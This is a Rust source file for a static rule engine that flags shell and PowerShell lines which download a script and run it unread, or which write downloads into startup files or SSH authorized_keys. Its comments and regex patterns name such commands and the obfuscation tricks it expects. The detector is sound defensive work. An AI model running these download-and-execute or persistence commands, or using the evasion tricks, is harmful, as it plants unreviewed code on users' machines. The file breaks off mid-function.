//! The download-and-run and startup-file download rules, read like the Node `pipe_to_shell` and
//! `rc_download` rules: a download whose output is run by a shell, python, node, perl, ruby or PowerShell
//! without anyone reading it (`curl URL | sh`, `sh -c "$(curl URL)"`, `bash <(curl URL)`, `iwr URL | iex`),
//! and a download written into a shell startup file or the SSH authorized_keys file (`curl URL >> ~/.bashrc`).
//!
//! The text is read the way a POSIX shell reads it before it runs anything, as far as a static reader can:
//! quotes, backslashes and ANSI-C strings are removed, literal variables assigned earlier on the line and
//! `$(echo word)` are filled in, brace lists and wildcards in a program name are read as every program they can
//! stand for, and wrappers (`env`, `sudo`, `nohup`, `timeout`, ...) are skipped. Nothing is ever run. Every
//! loop is bounded: text over the size cap is read in pieces, and a line with more commands, wrappers,
//! readings or nesting than the caps is refused rather than guessed at.

use super::decode_ansi_c_escape;
use regex::Regex;
use std::collections::HashMap;
use std::sync::LazyLock;

/// The most text read as one piece; longer text is cut at white space and each piece is read on its own.
const MAX_BYTES: usize = 200 * 1024;
/// Nested command substitutions and `sh -c` strings read; deeper is refused.
const MAX_DEPTH: u8 = 4;
/// Commands read in one piece of text; more is refused.
const MAX_COMMANDS: usize = 50_000;
/// Variables kept, and the longest value of one; more or longer is refused.
const MAX_VARS: usize = 64;
const MAX_VAR_LEN: usize = 4096;
/// Words a brace list can expand to, and readings of one pipeline checked; more is refused.
const MAX_BRACE_WORDS: usize = 256;
const MAX_READINGS: usize = 64;
/// Wrappers skipped in a row; more is refused.
const MAX_WRAPPERS: usize = 32;
/// Longest `${...}` or glob pattern looked at.
const MAX_PATTERN: usize = 256;

/// What the rules found.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Hit {
    /// A download that is run as a script without being read.
    PipeToShell,
    /// A download written into a shell startup file.
    RcDownload,
    /// More than the caps allow: refused, not guessed at.
    Overflow,
}

impl Hit {
    pub fn reason(self) -> &'static str {
        match self {
            Hit::PipeToShell => "it downloads a script and runs it without anyone reading it first",
            Hit::RcDownload => {
                "it writes downloaded content into a shell startup file or the SSH authorized_keys file"
            }
            Hit::Overflow => {
                "it has more commands than can be checked, so it is refused rather than guessed at"
            }
        }
    }
}

const DOWNLOADERS: &[&str] = &[
    "curl",
    "wget",
    "wget2",
    "iwr",
    "irm",
    "invoke-webrequest",
    "invoke-restmethod",
    "aria2c",
    "fetch",
    "http",
    "https",
    "xh",
    "xhs",
    "lynx",
    "w3m",
    "links",
    "elinks",
    "axel",
    "lwp-request",
];
const SHELLS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "ash", "mksh", "rbash", "fish", "csh", "tcsh", "nu",
];
const POWERSHELLS: &[&str] = &["pwsh", "powershell"];
const INTERPRETERS: &[&str] = &[
    "python", "python3", "pypy", "node", "nodejs", "perl", "ruby",
];
const KEYWORDS: &[&str] = &[
    "{", "then", "do", "else", "elif", "if", "while", "until", "!",
];
const SUDO_VALUE_FLAGS: &[&str] = &[
    "-u",
    "-g",
    "-h",
    "-p",
    "-C",
    "-T",
    "-r",
    "-t",
    "-U",
    "-R",
    "--user",
    "--group",
    "--host",
    "--prompt",
    "--role",
    "--type",
    "--other-user",
    "--close-from",
];
const RC_NAMES: &[&str] = &[
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".bash_aliases",
    ".profile",
    ".zshrc",
    ".zprofile",
    ".zshenv",
    ".zlogin",
    ".zlogout",
    ".kshrc",
    ".mkshrc",
    ".cshrc",
    ".tcshrc",
    ".login",
    ".logout",
    ".xprofile",
    ".xinitrc",
    ".xsession",
    ".xsessionrc",
    ".inputrc",
];

fn re(p: &str) -> Regex {
    Regex::new(p).expect("static pattern")
}

static RC_UNIX: LazyLock<Regex> = LazyLock::new(|| {
    re(concat!(
        r"/\.(?:bashrc|bash_profile|bash_login|bash_logout|bash_aliases|profile|zshrc|zprofile|zshenv|zlogin|zlogout|kshrc|mkshrc|cshrc|tcshrc|login|logout|xprofile|xinitrc|xsession|xsessionrc|inputrc)$",
        r"|/\.ssh/authorized_keys2?$|/fish/config\.fish$|/fish/conf\.d/[^/]+\.fish$|/autostart/[^/]+\.desktop$|/environment\.d/[^/]+\.conf$",
        r"|^/etc/(?:zshenv|zprofile|csh\.cshrc|csh\.login|bash\.bash_logout|zsh/zshenv|zsh/zprofile|zsh/zlogin)$",
        r"|^/etc/(?:profile|bash\.bashrc|zshrc|zsh/zshrc|environment)$|^/etc/profile\.d/"
    ))
});
static RC_PS: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)^\$profile(?:\.\w+)?$|(?:^|[\\/])(?:microsoft\.[a-z0-9.]+_)?profile\.ps1$")
});
static OUT_FLAG_GLUED: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*?[oO](.+)$"));
static OUT_FLAG: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)^-[A-Za-z]*[o]$|^--output(?:-document)?$|^-out(?:f(?:i(?:l(?:e)?)?)?)?$")
});
static OUT_FLAG_VALUE: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)^(?:--output|--output-document|-OutFile)[=:](.*)$"));
static SEQUENCE: LazyLock<Regex> =
    LazyLock::new(|| re(r"\{(?:([A-Za-z])\.\.([A-Za-z])|(\d{1,2})\.\.(\d{1,2}))\}"));
static INTERP_NAME: LazyLock<Regex> =
    LazyLock::new(|| re(r"^(?:py|python|pypy|node|nodejs|perl|ruby)(?:\d+(?:\.\d+){0,5})?$"));
static SHELL_C_FLAG: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*c[A-Za-z]*$"));
static SHELL_CN_FLAG: LazyLock<Regex> = LazyLock::new(|| re(r"^-[A-Za-z]*[cn][A-Za-z]*$"));
static ASSIGN: LazyLock<Regex> = LazyLock::new(|| re(r"^[A-Za-z_][A-Za-z0-9_]*="));

// PowerShell.
static PS_DL_START: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget)\b|\bdownloadstring\(")
});
static PS_IEX_STAGE: LazyLock<Regex> =
    LazyLock::new(|| re(r"(?i)[|{(&]\s*(?:&\s*)?(?:iex|invoke-expression)\b"));
static PS_CALL: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"(?i)(?:^|[\s;&|(])(?:iex|invoke-expression)\b[\s($]*(?:\(\s*)*(?:iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget|new-object\s+(?:system\.)?net\.webclient)\b",
    )
});
static PS_DL_WORD: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r"(?i)(?:^|[\s(|;{])(?:iwr|irm|invoke-webrequest|invoke-restmethod|curl|wget)\b|\bdownloadstring\s*\(|\bnew-object\s+(?:system\.)?net\.webclient\b",
    )
});
static PS_WRITER: LazyLock<Regex> = LazyLock::new(|| {
    re(r"(?i)(?:^|[\s|;(&{])(?:add-content|set-content|out-file|ac|sc|tee-object)\b")
});
static PS_PROFILE: LazyLock<Regex> = LazyLock::new(|| {
    re(
        r#"(?i)\$profile(?:\.\w+)?(?:[^\w.]|$)|(?:^|[\s\\/"'])(?:microsoft\.[a-z0-9.]+_)?profile\.ps1\b"#,
    )
});
static PS_NEXT_PIPE: LazyLock<Regex> = LazyLock::new(|| re(r"\r?\n[ \t]*\|"));
static PS_PIECE_SPLIT: LazyLock<Regex> = LazyLock::new(|| re(r";|\r?\n|&&|\|\|"));

/// Check one text. Long text is read in pieces cut at white space.
pub fn check(text: &str) -> Option<Hit> {
    let mut rest = text;
    while !rest.is_empty() {
        let piece = take_piece(rest);
        rest = &rest[piece.len()..];
        if let Some(h) = check_piece(piece) {
            return Some(h);
        }
    }
    None
}

/// The first piece of `text`: all of it, or at most MAX_BYTES cut after the last line break or space.
fn take_piece(text: &str) -> &str {
    if text.len() <= MAX_BYTES {
        return text;
    }
    let mut end = MAX_BYTES;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    let head = &text[..end];
    let cut = head
        .rfind('\n')
        .or_else(|| head.rfind(' '))
        .map(|p| p + 1)
        .unwrap_or(end);
    &text[..cut.max(1)]
}

fn check_piece(text: &str) -> Option<Hit> {
    if let Some(h) = ps_check(text) {
        return Some(h);
    }
    let mut st = State::default();
    analyze_text(text, 0, &mut st);
    st.hit
}

// ---------------------------------------------------------------------------------------------
// PowerShell
// ---------------------------------------------------------------------------------------------

/// PowerShell escapes a character with a backtick (`i`wr`). Only a backtick inside a word counts.
fn ps_untick(text: &str) -> String {
    let chars: Vec<char> = text.chars().collect();
    let mut out = String::with_capacity(text.len());
    for (i, &c) in chars.iter().enumerate() {
        if c == '`' {
            let before_ok = i == 0
                || chars[i - 1].is_whitespace()
                || chars[i - 1].is_ascii_alphanumeric()
                || "|;&(_.-".contains(chars[i - 1]);
            let after_ok = chars
                .get(i + 1)
                .is_some_and(|n| n.is_ascii_alphabetic() || *n == '-');
            if before_ok && after_ok {
                continue;
            }
        }
        out.push(c);
    }
    out
}

/// Statements cut at `;` and line breaks outside quotes and parentheses; a line break after a pipe continues.
fn ps_statements(text: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let (mut depth, mut quote, mut start) = (0usize, None::<char>, 0usize);
    let bytes = text.as_bytes();
    for (i, c) in text.char_indices() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            }
            continue;
        }
        match c {
            '\'' | '"' => quote = Some(c),
            '(' => depth += 1,
            ')' => depth = depth.saturating_sub(1),
            ';' | '\n' if depth == 0 => {
                if c == '\n' {
                    let mut j = i;
                    while j > start && matches!(bytes[j - 1], b' ' | b'\t' | b'\r') {
                        j -= 1;
                    }
                    if j > start && bytes[j - 1] == b'|' {
                        continue;
                    }
                }
                out.push(&text[start..i]);
                start = i + 1;
            }
            _ => {}
        }
    }
    out.push(&text[start..]);
    out
}

fn ps_check(text: &str) -> Option<Hit> {
    let text = PS_NEXT_PIPE
        .replace_all(&ps_untick(text), " |")
        .into_owned();
    let lower = text.to_ascii_lowercase();
    let lower_has = |w: &str| lower.contains(w);
    if !(lower_has("iex")
        || lower_has("invoke-expression")
        || lower_has("profile")
        || lower_has("download")
        || lower_has("webclient"))
    {
        return None;
    }
    for stmt in ps_statements(&text) {
        if let Some(m) = PS_DL_START.find(stmt) {
            if let Some(p) = stmt[m.end()..].find('|') {
                if PS_IEX_STAGE.is_match(&stmt[m.end() + p..]) {
                    return Some(Hit::PipeToShell);
                }
            }
        }
    }
    if PS_CALL.is_match(&text) {
        return Some(Hit::PipeToShell);
    }
    if PS_WRITER.is_match(&text) && PS_PROFILE.is_match(&text) {
        for piece in PS_PIECE_SPLIT.split(&text) {
            if PS_WRITER.is_match(piece) && PS_PROFILE.is_match(piece) && PS_DL_WORD.is_match(piece)
            {
                return Some(Hit::RcDownload);
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------
// Reading a POSIX shell line
// ---------------------------------------------------------------------------------------------

#[derive(Clone, Default, Debug)]
struct Word {
    text: String,
    /// The word holds a download substitution: `$(curl URL)`, a backtick one, `<(curl URL)`, or a variable
    /// assigned from one.
    dl: bool,
    /// The substitution is the start of the word (`"$(curl URL)"`), so the word is the downloaded text.
    dl_lead: bool,
}

#[derive(Clone, Default, Debug)]
struct Redir {
    /// The operator without a file descriptor number: `>`, `>>`, `>|`, `&>`, `<`, `<<<`, ...
    op: String,
    target: Word,
}

#[derive(Clone, Default, Debug)]
struct Cmd {
    words: Vec<Word>,
    redirs: Vec<Redir>,
}

type Pipeline = Vec<Cmd>;

#[derive(Clone)]
struct Var {
    value: String,
    dl: bool,
}

#[derive(Default)]
struct State {
    vars: HashMap<String, Var>,
    hit: Option<Hit>,
    commands: usize,
}

impl State {
    fn flag(&mut self, h: Hit) {
        if self.hit.is_none() || (h != Hit::Overflow && self.hit == Some(Hit::Overflow)) {
            self.hit = Some(h);
        }
    }
}

/// Lex and check a text as a command line, one level deeper than its caller.
fn analyze_text(text: &str, depth: u8, st: &mut State) {
    if depth > MAX_DEPTH {
        st.flag(Hit::Overflow);
        return;
    }
    let mut lx = Lexer {
        s: text.chars().collect(),
        i: 0,
        depth,
        st,
    };
    let pipes = lx.lex_all();
    check_pipelines(&pipes, st, depth);
}

struct Lexer<'a> {
    s: Vec<char>,
    i: usize,
    depth: u8,
    st: &'a mut State,
}

impl Lexer<'_> {
    fn peek(&self, k: usize) -> Option<char> {
        self.s.get(self.i + k).copied()
    }

    fn lex_all(&mut self) -> Vec<Pipeline> {
        let mut pipes: Vec<Pipeline> = Vec::new();
        let mut pipe: Pipeline = Vec::new();
        let mut cmd = Cmd::default();
        let n = self.s.len();
        while self.i < n && self.st.hit.is_none() {
            let c = self.s[self.i];
            match c {
                ' ' | '\t' | '\r' | '(' | ')' => self.i += 1,
                '\\' if self.peek(1) == Some('\n') => self.i += 2,
                '\n' | ';' => {
                    self.i += 1;
                    self.end_cmd(&mut cmd, &mut pipe);
                    end_pipe(&mut pipe, &mut pipes);
                }
                '#' => {
                    while self.i < n && self.s[self.i] != '\n' {
                        self.i += 1;
                    }
                }
                '&' => {
                    if self.peek(1) == Some('>') {
                        self.read_redirect(&mut cmd);
                    } else {
                        self.i += if self.peek(1) == Some('&') { 2 } else { 1 };
                        self.end_cmd(&mut cmd, &mut pipe);
                        end_pipe(&mut pipe, &mut pipes);
                    }
                }
                '|' => {
                    if self.peek(1) == Some('|') {
                        self.i += 2;
                        self.end_cmd(&mut cmd, &mut pipe);
                        end_pipe(&mut pipe, &mut pipes);
                    } else {
                        self.i += if self.peek(1) == Some('&') { 2 } else { 1 };
                        self.end_cmd(&mut cmd, &mut pipe);
                        // The next stage may start on the next line.
                        while self.i < n && matches!(self.s[self.i], ' ' | '\t' | '\r' | '\n') {
                            self.i += 1;
                        }
                    }
                }
                '<' | '>' if self.peek(1) != Some('(') => self.read_redirect(&mut cmd),
                _ => {
                    let w = self.read_word();
                    let all_digits =
                        !w.text.is_empty() && w.text.bytes().all(|b| b.is_ascii_digit()) && !w.dl;
                    if all_digits
                        && matches!(self.peek(0), Some('<' | '>'))
                        && self.peek(1) != Some('(')
                    {
                        // a file descriptor number in front of a redirection
                        continue;
                    }
                    for part in w.text.split('\u{1}') {
                        if !part.is_empty() || w.text.is_empty() {
                            cmd.words.push(Word {
                                text: part.to_string(),
                                dl: w.dl,
                                dl_lead: w.dl_lead,
                            });
                        }
                    }
                }
            }
        }
        self.end_cmd(&mut cmd, &mut pipe);
        end_pipe(&mut pipe, &mut pipes);
        pipes
    }

    fn end_cmd(&mut self, cmd: &mut Cmd, pipe: &mut Pipeline) {
        if cmd.words.is_empty() && cmd.redirs.is_empty() {
            return;
        }
        self.st.commands += 1;
        if self.st.commands > MAX_COMMANDS {
            self.st.flag(Hit::Overflow);
        }
        self.record_assignments(cmd);
        pipe.push(std::mem::take(cmd));
    }

    /// `X=value` (also after export, declare, local, readonly) with no command after it sets a variable.
    fn record_assignments(&mut self, cmd: &Cmd) {
        let mut idx = 0;
        if let Some(first) = cmd.words.first() {
            if matches!(
                first.text.as_str(),
                "export" | "declare" | "typeset" | "local" | "readonly"
            ) {
                idx = 1;
                while idx < cmd.words.len() && cmd.words[idx].text.starts_with('-') {
                    idx += 1;
                }
            }
        }
        let assigns = &cmd.words[idx..];
        if assigns.is_empty() || !assigns.iter().all(|w| ASSIGN.is_match(&w.text)) {
            return;
        }
        for w in assigns {
            let eq = w.text.find('=').unwrap_or(0);
            let (name, value) = (&w.text[..eq], &w.text[eq + 1..]);
            if value.len() > MAX_VAR_LEN
                || (self.st.vars.len() >= MAX_VARS && !self.st.vars.contains_key(name))
            {
                self.st.flag(Hit::Overflow);
                return;
            }
            self.st.vars.insert(
                name.to_string(),
                Var {
                    value: value.to_string(),
                    dl: w.dl,
                },
            );
        }
    }

    fn at_end_of_command(&self) -> bool {
        matches!(
            self.peek(0),
            None | Some('\n' | ';' | '&' | '|' | '(' | ')')
        )
    }

    fn read_redirect(&mut self, cmd: &mut Cmd) {
        let mut op = String::new();
        if self.s[self.i] == '&' {
            op.push('&');
            self.i += 1;
        }
        let c = self.s[self.i];
        op.push(c);
        self.i += 1;
        while let Some(d) = self.peek(0) {
            let more = if c == '>' {
                matches!(d, '>' | '|' | '&')
            } else {
                matches!(d, '<' | '&' | '-')
            };
            if more && op.len() < 4 {
                op.push(d);
                self.i += 1;
            } else {
                break;
            }
        }
        while matches!(self.peek(0), Some(' ' | '\t')) {
            self.i += 1;
        }
        let target = if self.at_end_of_command() {
            Word::default()
        } else {
            self.read_word()
        };
        cmd.redirs.push(Redir { op, target });
    }

    fn read_word(&mut self) -> Word {
        let mut w = Word::default();
        let n = self.s.len();
        while self.i < n && self.st.hit.is_none() {
            let c = self.s[self.i];
            match c {
                ' ' | '\t' | '\n' | '\r' | ';' | '&' | '|' | '(' | ')' => break,
                '<' | '>' => {
                    if self.peek(1) == Some('(') {
                        self.i += 2;
                        self.read_subst(&mut w, ')');
                    } else {
                        break;
                    }
                }
                '\\' => match self.peek(1) {
                    Some('\n') => self.i += 2,
                    Some(ch) => {
                        w.text.push(ch);
                        self.i += 2;
                    }
                    None => self.i += 1,
                },
                '\'' => {
                    self.i += 1;
                    while self.i < n && self.s[self.i] != '\'' {
                        w.text.push(self.s[self.i]);
                        self.i += 1;
                    }
                    self.i += 1;
                }
                '"' => {
                    self.i += 1;
                    self.read_dq(&mut w);
                }
                '$' => self.read_dollar(&mut w, false),
                '`' => {
                    self.i += 1;
                    self.read_subst(&mut w, '`');
                }
                _ => {
                    w.text.push(c);
                    self.i += 1;
                }
            }
        }
        w
    }

    fn read_dq(&mut self, w: &mut Word) {
        let n = self.s.len();
        while self.i < n && self.st.hit.is_none() {
            let c = self.s[self.i];
            match c {
                '"' => {
                    self.i += 1;
                    return;
                }
                '\\' => match self.peek(1) {
                    Some('\n') => self.i += 2,
                    Some(ch @ ('"' | '\\' | '$' | '`')) => {
                        w.text.push(ch);
                        self.i += 2;
                    }
                    _ => {
                        w.text.push('\\');
                        self.i += 1;
                    }
                },
                '$' => self.read_dollar(w, true),
                '`' => {
                    self.i += 1;
                    self.read_subst(w, '`');
                }
                _ => {
                    w.text.push(c);
                    self.i += 1;
                }
            }
        }
    }

    /// At a `$`: a command substitution, `${NAME}`, `$NAME`, an ANSI-C string or a plain dollar sign.
    fn read_dollar(&mut self, w: &mut Word, in_dq: bool) {
        let n = self.s.len();
        match self.peek(1) {
            Some('(') if self.peek(2) != Some('(') => {
                self.i += 2;
                self.read_subst(w, ')');
            }
            Some('{') => {
                let start = self.i + 2;
                let mut j = start;
                while j < n && self.s[j] != '}' && j - start <= MAX_PATTERN {
                    j += 1;
                }
                if j >= n || self.s[j] != '}' {
                    w.text.push('$');
                    self.i += 1;
                    return;
                }
                let name: String = self.s[start..j].iter().collect();
                self.i = j + 1;
                if name.starts_with("IFS") {
                    w.text.push('\u{1}');
                } else if is_ident(&name) {
                    self.push_var(w, &name, &format!("${{{name}}}"), in_dq);
                } else {
                    w.text.push_str(&format!("${{{name}}}"));
                }
            }
            Some('\'') if !in_dq => {
                self.i += 2;
                while self.i < n && self.s[self.i] != '\'' {
                    if self.s[self.i] == '\\' && self.i + 1 < n {
                        self.i = decode_ansi_c_escape(&self.s, self.i + 1, &mut w.text);
                    } else {
                        w.text.push(self.s[self.i]);
                        self.i += 1;
                    }
                }
                self.i += 1;
            }
            Some('"') if !in_dq => self.i += 1,
            Some(c) if c.is_ascii_alphabetic() || c == '_' => {
                let start = self.i + 1;
                let mut j = start;
                while j < n && (self.s[j].is_ascii_alphanumeric() || self.s[j] == '_') {
                    j += 1;
                }
                let name: String = self.s[start..j].iter().collect();
                self.i = j;
                if name == "IFS" {
                    w.text.push('\u{1}');
                } else {
                    self.push_var(w, &name, &format!("${name}"), in_dq);
                }
            }
            _ => {
                w.text.push('$');
                self.i += 1;
            }
        }
    }

    fn push_var(&mut self, w: &mut Word, name: &str, literal: &str, in_dq: bool) {
        match self.st.vars.get(name) {
            Some(v) => {
                let lead = w.text.trim().is_empty();
                if in_dq {
                    w.text.push_str(&v.value);
                } else {
                    // an unquoted value is split into words at white space
                    w.text.push_str(
                        &v.value
                            .chars()
                            .map(|c| if c.is_whitespace() { '\u{1}' } else { c })
                            .collect::<String>(),
                    );
                }
                if v.dl {
                    w.dl = true;
                    w.dl_lead |= lead;
                }
            }
            None => w.text.push_str(literal),
        }
    }

    /// Read the body of a `$( )`, `<( )` or backtick substitution (the opener is already consumed) and push
    /// its value into the word.
    fn read_subst(&mut self, w: &mut Word, close: char) {
        let n = self.s.len();
        let start = self.i;
        let mut inner: Vec<char> = Vec::new();
        if close == '`' {
            while self.i < n && self.s[self.i] != '`' {
                if self.s[self.i] == '\\' && matches!(self.peek(1), Some('`' | '\\' | '$')) {
                    self.i += 1;
                }
                inner.push(self.s[self.i]);
                self.i += 1;
            }
            self.i = (self.i + 1).min(n);
        } else {
            let end = subst_end(&self.s, start);
            inner.extend_from_slice(&self.s[start..end]);
            self.i = (end + 1).min(n);
        }
        let lead = w.text.trim().is_empty();
        let (value, dl) = self.run_subst(inner);
        w.text.push_str(&value);
        if dl {
            w.dl = true;
            w.dl_lead |= lead;
        }
    }

    /// Read the text of a substitution as a command line (hits inside it count) and return what it prints, when
    /// that is plain (`echo word`), and whether it downloads.
    fn run_subst(&mut self, inner: Vec<char>) -> (String, bool) {
        if self.depth >= MAX_DEPTH {
            self.st.flag(Hit::Overflow);
            return ("$(?)".to_string(), false);
        }
        let mut lx = Lexer {
            s: inner,
            i: 0,
            depth: self.depth + 1,
            st: &mut *self.st,
        };
        let pipes = lx.lex_all();
        let depth = self.depth + 1;
        let dl = pipes.iter().any(|p| p.iter().any(cmd_downloads));
        check_pipelines(&pipes, self.st, depth);
        let value = echo_value(&pipes).unwrap_or_else(|| "$(?)".to_string());
        (value, dl)
    }
}

fn end_pipe(pipe: &mut Pipeline, pipes: &mut Vec<Pipeline>) {
    if !pipe.is_empty() {
        pipes.push(std::mem::take(pipe));
    }
}

fn is_ident(s: &str) -> bool {
    let mut cs = s.chars();
    cs.next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && cs.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Where the body of a substitution that starts at `from` ends (the index of its closing parenthesis, or the end
/// of the text when it is not closed): parentheses nest, quotes and backslashes are skipped.
fn subst_end(s: &[char], from: usize) -> usize {
    let mut depth = 1usize;
    let mut i = from;
    while i < s.len() {
        match s[i] {
            '\\' => i += 1,
            '\'' => {
                i += 1;
                while i < s.len() && s[i] != '\'' {
                    i += 1;
                }
            }
            '"' => {
                i += 1;
                while i < s.len() && s[i] != '"' {
                    if s[i] == '\\' {
                        i += 1;
                    } else if s[i] == '$' && s.get(i + 1) == Some(&'(') {
                        i = subst_end(s, i + 2);
                    }
                    i += 1;
                }
            }
            '(' => depth += 1,
            ')' => {
                depth -= 1;
                if depth == 0 {
                    return i;
                }
            }
            _ => {}
        }
        i += 1;
    }
    s.len()
}

/// What `echo words` or `printf words` prints, when the substitution is only that.
fn echo_value(pipes: &[Pipeline]) -> Option<String> {
    let [pipe] = pipes else { return None };
    let [cmd] = pipe.as_slice() else { return None };
    let mut st = State::default();
    let un = unwrap(&cmd.words, &mut st);
    let args = &cmd.words[un.start..];
    let name = program_name(&args.first()?.text);
    if name != "echo" && name != "printf" {
        return None;
    }
    let words: Vec<&str> = args[1..]
        .iter()
        .map(|w| w.text.as_str())
        .skip_while(|w| name == "echo" && matches!(*w, "-n" | "-e" | "-E" | "-ne" | "-en"))
        .collect();
    if name == "printf" {
        let (fmt, rest) = words.split_first()?;
        if *fmt == "%s" || *fmt == "%s\\n" {
            return Some(rest.join(" "));
        }
        return if fmt.contains('%') {
            None
        } else {
            Some(fmt.to_string())
        };
    }
    Some(words.join(" "))
}

fn cmd_downloads(cmd: &Cmd) -> bool {
    let mut st = State::default();
    let un = unwrap(&cmd.words, &mut st);
    let head_dl = cmd
        .words
        .get(un.start)
        .is_some_and(|w| kind_of(&w.text) == Kind::Downloader);
    head_dl || cmd.words.iter().any(|w| w.dl) || cmd.redirs.iter().any(|r| r.target.dl)
}

// ---------------------------------------------------------------------------------------------
// Program names, wrappers and wildcards
// ---------------------------------------------------------------------------------------------

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Kind {
    Downloader,
    Shell,
    Pwsh,
    Interp(&'static str),
    Other,
}

fn program_name(text: &str) -> String {
    let t = text.trim_start_matches('\\');
    let last = t.rsplit(['/', '\\']).next().unwrap_or("");
    let l = last.to_ascii_lowercase();
    l.strip_suffix(".exe").unwrap_or(&l).to_string()
}

fn interp_kind(name: &str) -> Option<&'static str> {
    if !INTERP_NAME.is_match(name) {
        return None;
    }
    Some(if name.starts_with("py") {
        "py"
    } else if name.starts_with("node") {
        "node"
    } else if name.starts_with("perl") {
        "perl"
    } else {
        "ruby"
    })
}

fn has_glob(s: &str) -> bool {
    s.contains(['*', '?', '['])
}

/// A wildcard pattern with at least one literal character outside any `[...]` group.
fn usable_glob(s: &str) -> bool {
    if s.len() > MAX_PATTERN || !has_glob(s) {
        return false;
    }
    let (mut in_set, mut literal) = (false, false);
    for c in s.chars() {
        match c {
            '[' if !in_set => in_set = true,
            ']' if in_set => in_set = false,
            '*' | '?' => {}
            _ if !in_set => literal = true,
            _ => {}
        }
    }
    literal
}

fn kind_of(text: &str) -> Kind {
    let name = program_name(text);
    if name.is_empty() {
        return Kind::Other;
    }
    if DOWNLOADERS.contains(&name.as_str()) {
        return Kind::Downloader;
    }
    if SHELLS.contains(&name.as_str()) {
        return Kind::Shell;
    }
    if POWERSHELLS.contains(&name.as_str()) {
        return Kind::Pwsh;
    }
    if let Some(k) = interp_kind(&name) {
        return Kind::Interp(k);
    }
    if usable_glob(&name) {
        if DOWNLOADERS.iter().any(|c| glob_match(&name, c)) {
            return Kind::Downloader;
        }
        if SHELLS.iter().any(|c| glob_match(&name, c)) {
            return Kind::Shell;
        }
        if POWERSHELLS.iter().any(|c| glob_match(&name, c)) {
            return Kind::Pwsh;
        }
        if let Some(c) = INTERPRETERS.iter().find(|c| glob_match(&name, c)) {
            return Kind::Interp(interp_kind(c).unwrap_or("py"));
        }
    }
    Kind::Other
}

/// Shell wildcard match of `pat` (`*`, `?`, `[set]`, `[!set]`) against `text`.
fn glob_match(pat: &str, text: &str) -> bool {
    let p: Vec<char> = pat.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star: Option<(usize, usize)> = None;
    while ti < t.len() {
        let step = if pi < p.len() {
            match p[pi] {
                '*' => {
                    star = Some((pi, ti));
                    pi += 1;
                    continue;
                }
                '?' => Some(1),
                '[' => class_match(&p, pi, t[ti]),
                c => (c == t[ti]).then_some(1),
            }
        } else {
            None
        };
        match step {
            Some(_) => {
                pi = if p[pi] == '[' {
                    class_end(&p, pi).unwrap_or(pi + 1)
                } else {
                    pi + 1
                };
                ti += 1;
            }
            None => match star {
                Some((sp, st)) => {
                    pi = sp + 1;
                    ti = st + 1;
                    star = Some((sp, st + 1));
                }
                None => return false,
            },
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

/// The index just after the `]` of the class that opens at `open`.
fn class_end(p: &[char], open: usize) -> Option<usize> {
    let mut j = open + 1;
    if matches!(p.get(j), Some('!' | '^')) {
        j += 1;
    }
    if p.get(j) == Some(&']') {
        j += 1;
    }
    while j < p.len() && p[j] != ']' {
        j += 1;
    }
    (j < p.len()).then_some(j + 1)
}

fn class_match(p: &[char], open: usize, c: char) -> Option<usize> {
    let end = class_end(p, open)?;
    let mut j = open + 1;
    let negate = matches!(p.get(j), Some('!' | '^'));
    if negate {
        j += 1;
    }
    let mut hit = false;
    while j < end - 1 {
        if j + 2 < end - 1 && p[j + 1] == '-' {
            hit |= p[j] <= c && c <= p[j + 2];
            j += 3;
        } else {
            hit |= p[j] == c;
            j += 1;
        }
    }
    (hit != negate).then_some(1)
}

struct Un {
    /// Index of the program word.
    start: usize,
    /// The folder an `env -C` or `sudo -D` moved to.
    dir: Option<String>,
    /// A wrapper option that is not known was skipped, so the program may start later.
    unsure: bool,
}

/// Skip assignments, shell keywords and wrappers (`env`, `sudo`, `command`, `nohup`, `timeout`, ...).
fn unwrap(words: &[Word], st: &mut State) -> Un {
    let mut i = 0;
    let mut dir = None;
    let mut unsure = false;
    for guard in 0.. {
        while i < words.len()
            && (ASSIGN.is_match(&words[i].text) || KEYWORDS.contains(&words[i].text.as_str()))
        {
            i += 1;
        }
        if i >= words.len() {
            break;
        }
        let name = program_name(&words[i].text);
        let wrapper = matches!(
            name.as_str(),
            "sudo"
                | "doas"
                | "env"
                | "command"
                | "exec"
                | "nohup"
                | "time"
                | "builtin"
                | "setsid"
                | "nice"
                | "ionice"
                | "timeout"
                | "stdbuf"
        );
        if !wrapper {
            break;
        }
        if guard >= MAX_WRAPPERS {
            st.flag(Hit::Overflow);
            break;
        }
        i += 1;
        let text = |k: usize| words.get(k).map(|w| w.text.as_str());
        match name.as_str() {
            "sudo" | "doas" => {
                while let Some(f) = text(i).filter(|f| f.starts_with('-')) {
                    i += 1;
                    if f == "-D" || f == "--chdir" {
                        dir = text(i).map(str::to_string);
                        i += 1;
                    } else if let Some(d) = f.strip_prefix("--chdir=") {
                        dir = Some(d.to_string());
                    } else if f.len() > 2 && f.starts_with("-D") {
                        dir = Some(f[2..].to_string());
                    } else if SUDO_VALUE_FLAGS.contains(&f) {
                        i += 1;
                    } else if !f.contains('=') && f != "--" {
                        unsure = true;
                    }
                }
            }
            "env" => {
                while let Some(f) = text(i).filter(|f| f.starts_with('-') || ASSIGN.is_match(f)) {
                    i += 1;
                    if !f.starts_with('-') || f == "--" {
                        continue;
